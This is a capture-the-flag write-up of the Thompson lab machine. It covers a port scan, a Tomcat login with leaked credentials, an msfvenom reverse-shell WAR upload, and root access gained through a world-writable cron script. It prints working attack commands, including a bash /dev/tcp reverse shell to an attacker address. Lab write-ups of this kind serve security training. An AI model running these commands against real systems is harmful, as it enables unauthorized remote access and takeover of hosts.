### 1. Port Scan

The assessment began with a port scan, which identified two open ports on the target.

```
scapot --target $TARGET -m top --banner --threads 5000
```

<img src="/budahacksecurity/uploads/md_images/thompson/thomp.png" style="max-width:100%; border-radius:8px;">

Next, we used Nmap NSE scripts to perform a more in-depth scan of the target.

```
sudo nmap -p22,8080 -sSVC --min-rate 5000 -T5 -Pn -n -vvv $TARGET
```

```
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 62 OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
8080/tcp open  http    syn-ack ttl 62 Apache Tomcat 8.5.5
| http-methods:
|_  Supported Methods: GET HEAD POST
|_http-favicon: Apache Tomcat
|_http-title: Apache Tomcat/8.5.5
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

We found an **Apache Tomcat 8.5.5** server on port 8080.

### 2. Exploitation

We found Tomcat credentials in the file returned by the `401 Unauthorized` error.

<img src="/budahacksecurity/uploads/md_images/thompson/thomp2.png" style="max-width:100%; border-radius:8px;">

After obtaining administrator access to the Tomcat panel, we uploaded a reverse shell `.war` file generated with `msfvenom` to gain remote code execution.

```
sudo msfvenom -p java/jsp_shell_reverse_tcp LHOST=<IP> LPORT=4444 -f war -o upload.war
```

<img src="/budahacksecurity/uploads/md_images/thompson/thomp3.png" style="max-width:100%; border-radius:8px;">

### 3. Post-Exploitation

We enumerated the target and discovered the user `jack`, along with the `user.txt` flag.

```
cat /etc/passwd | grep "/bin/bash" | cut -d':' -f1
root
jack
tomcat
```

After obtaining the `user.txt` flag, we continued enumerating the target and discovered a Bash script named `id.sh` in the `jack` user's home directory.

```
#!/bin/bash
id > test.txt
```

The script simply executes the `id` command and writes its output to the `test.txt` file.

Next, we examined the system's cron jobs and found the following entry:

```
* * * * * root cd /home/jack && bash id.sh
```

This cron job shows that every minute the `root` user changes to the `/home/jack` directory and executes the `id.sh` script using Bash.

When inspecting the script's permissions, we observed that it is configured with `777` permissions, meaning that any user on the system can read, write, and execute it. Since the script is executed periodically by `root`, an attacker can modify its contents so that arbitrary commands are executed with `root` privileges. This misconfiguration can be exploited to achieve privilege escalation, such as obtaining a root shell or reading the `root.txt` flag.

### 4. Privilege escalation to root

We overwrite the contents of `id.sh` with a reverse shell. When `root`'s cron job runs it (every minute), we will receive a shell with `root` privileges.

```
echo "bash -c 'exec bash -i &>/dev/tcp/192.168.159.19/9001 <&1'" > id.sh
```

<img src="/budahacksecurity/uploads/md_images/thompson/thomp4.png" style="max-width:100%; border-radius:8px;">

After waiting for the next cron execution, we received the connection as `root` and were able to read the `root.txt` flag, completing the Thompson machine.
